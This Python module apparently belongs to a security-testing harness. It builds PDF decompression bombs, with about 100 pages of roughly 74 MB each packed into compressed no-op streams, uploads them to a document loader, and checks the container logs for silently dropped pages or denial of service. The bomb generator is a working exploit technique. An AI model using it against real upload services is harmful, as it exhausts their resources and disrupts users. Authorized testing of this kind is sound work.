# ---
# Owner: Krinxy <dominic.bechtold@icloud.com>
# Contributors: Krinxy <dominic.bechtold@icloud.com>
# Last modified: 2026-11-23
# ---
import io
import subprocess
import time
import uuid
import zlib

from pypdf import PdfWriter
from pypdf.generic import DictionaryObject, NameObject, StreamObject

from ..client import LoggingClient


class PdfDecompressionBomb:
    NOOP_CHUNK = b"q Q " * 1000

    def __init__(self, flood_pages: int = 100, raw_per_page: int = 74_000_000):
        self.attack_id = "DP-002"
        self.name = "pdf_decompression_bomb"
        self.flood_pages = flood_pages
        self.raw_per_page = raw_per_page

    def _compressed_filler(self, raw_size: int) -> bytes:
        reps = raw_size // len(self.NOOP_CHUNK) + 1
        raw = (self.NOOP_CHUNK * reps)[:raw_size]
        return zlib.compress(raw, 6)

    def _plain_stream(self, data: bytes) -> StreamObject:
        stream_obj = StreamObject()
        stream_obj.set_data(data)
        return stream_obj

    def _bomb_stream(self, raw_size: int) -> StreamObject:
        stream_obj = self._plain_stream(self._compressed_filler(raw_size))
        stream_obj[NameObject("/Filter")] = NameObject("/FlateDecode")
        return stream_obj

    def _font_resources(self, writer: PdfWriter) -> DictionaryObject:
        font = DictionaryObject({
            NameObject("/Type"): NameObject("/Font"),
            NameObject("/Subtype"): NameObject("/Type1"),
            NameObject("/BaseFont"): NameObject("/Helvetica"),
        })
        font_ref = writer._add_object(font)
        return DictionaryObject({NameObject("/Font"): DictionaryObject({NameObject("/F1"): font_ref})})

    def _marker_stream(self, marker: str) -> StreamObject:
        return self._plain_stream(f"BT /F1 12 Tf 10 100 Td (DP-002 marker {marker}) Tj ET".encode())

    def _add_marker_page(self, writer: PdfWriter, marker: str) -> None:
        page = writer.add_blank_page(width=200, height=200)
        page[NameObject("/Resources")] = self._font_resources(writer)
        page[NameObject("/Contents")] = writer._add_object(self._marker_stream(marker))

    def _add_bomb_page(self, writer: PdfWriter, raw_size: int) -> None:
        page = writer.add_blank_page(width=200, height=200)
        page[NameObject("/Contents")] = writer._add_object(self._bomb_stream(raw_size))

    def _add_flood_pages(self, writer: PdfWriter, marker: str) -> None:
        self._add_marker_page(writer, marker)
        for _ in range(self.flood_pages):
            self._add_bomb_page(writer, self.raw_per_page)

    def _serialize(self, writer: PdfWriter) -> bytes:
        buf = io.BytesIO()
        writer.write(buf)
        return buf.getvalue()

    def _build_marker_plus_bomb(self, writer: PdfWriter, marker: str, over_cap_raw_size: int) -> None:
        self._add_marker_page(writer, marker)
        self._add_bomb_page(writer, over_cap_raw_size)

    def _marker_plus_overcap_bomb_bytes(self, marker: str, over_cap_raw_size: int) -> bytes:
        writer = PdfWriter()
        self._build_marker_plus_bomb(writer, marker, over_cap_raw_size)
        return self._serialize(writer)

    def _multi_stream_bomb_bytes(self, marker: str) -> bytes:
        writer = PdfWriter()
        self._add_flood_pages(writer, marker)
        return self._serialize(writer)

    def _loader_log_tail(self, container: str, lines: int = 60) -> str:
        result = subprocess.run(
            ["docker", "logs", container, "--tail", str(lines)],
            capture_output=True, text=True, timeout=15,
        )
        return result.stdout + result.stderr

    def run(self, cfg, run_dir) -> dict:
        loader = LoggingClient(cfg.loader_url, run_dir)
        drop_marker = f"DP002A-{uuid.uuid4().hex[:8]}"
        flood_marker = f"DP002B-{uuid.uuid4().hex[:8]}"

        drop_bytes = self._marker_plus_overcap_bomb_bytes(drop_marker, self.raw_per_page + 5_000_000)
        drop_resp = loader.request(
            "POST", "/upload-documents",
            files=[("files", ("dp002_marker_plus_overcap_bomb.pdf", io.BytesIO(drop_bytes), "application/pdf"))],
            data={"document_tag": "General"}, timeout=120,
        )
        drop_json = drop_resp.json() if drop_resp.status_code == 200 else {}
        drop_reported_success = bool(drop_json.get("success"))
        drop_log_tail = self._loader_log_tail(cfg.loader_container)
        drop_both_pages_loaded = "Gesamtzahl geladener Dokumente: 2" in drop_log_tail
        drop_silent_no_error_logged = "FEHLER" not in drop_log_tail

        t0 = time.time()
        multi_bytes = self._multi_stream_bomb_bytes(flood_marker)
        build_elapsed_s = round(time.time() - t0, 2)

        t1 = time.time()
        multi_resp = loader.request(
            "POST", "/upload-documents",
            files=[("files", ("dp002_multi_stream_bomb.pdf", io.BytesIO(multi_bytes), "application/pdf"))],
            data={"document_tag": "General"}, timeout=180,
        )
        upload_elapsed_s = round(time.time() - t1, 2)
        multi_json = multi_resp.json() if multi_resp.status_code == 200 else {}
        multi_stream_ingest_ok = bool(multi_json.get("success"))

        return {
            "attack_id": self.attack_id,
            "drop_marker_planted": drop_marker,
            "drop_on_disk_bytes": len(drop_bytes),
            "drop_reported_success": drop_reported_success,
            "drop_both_pages_loaded_per_logs": drop_both_pages_loaded,
            "drop_silent_no_error_logged": drop_silent_no_error_logged,
            "silent_bomb_page_drop_confirmed": (
                drop_reported_success and drop_both_pages_loaded and drop_silent_no_error_logged
            ),
            "flood_pages": self.flood_pages,
            "raw_per_page": self.raw_per_page,
            "total_decompressed_bytes": self.raw_per_page * self.flood_pages,
            "multi_stream_on_disk_bytes": len(multi_bytes),
            "multi_stream_build_elapsed_s": build_elapsed_s,
            "multi_stream_upload_elapsed_s": upload_elapsed_s,
            "multi_stream_ingest_ok": multi_stream_ingest_ok,
            "flood_marker_planted": flood_marker,
            "dos_via_fanout_confirmed": multi_stream_ingest_ok and upload_elapsed_s > 5,
            "hypothesis_confirmed": (
                drop_reported_success and drop_both_pages_loaded and drop_silent_no_error_logged
            ) or (multi_stream_ingest_ok and upload_elapsed_s > 5),
        }
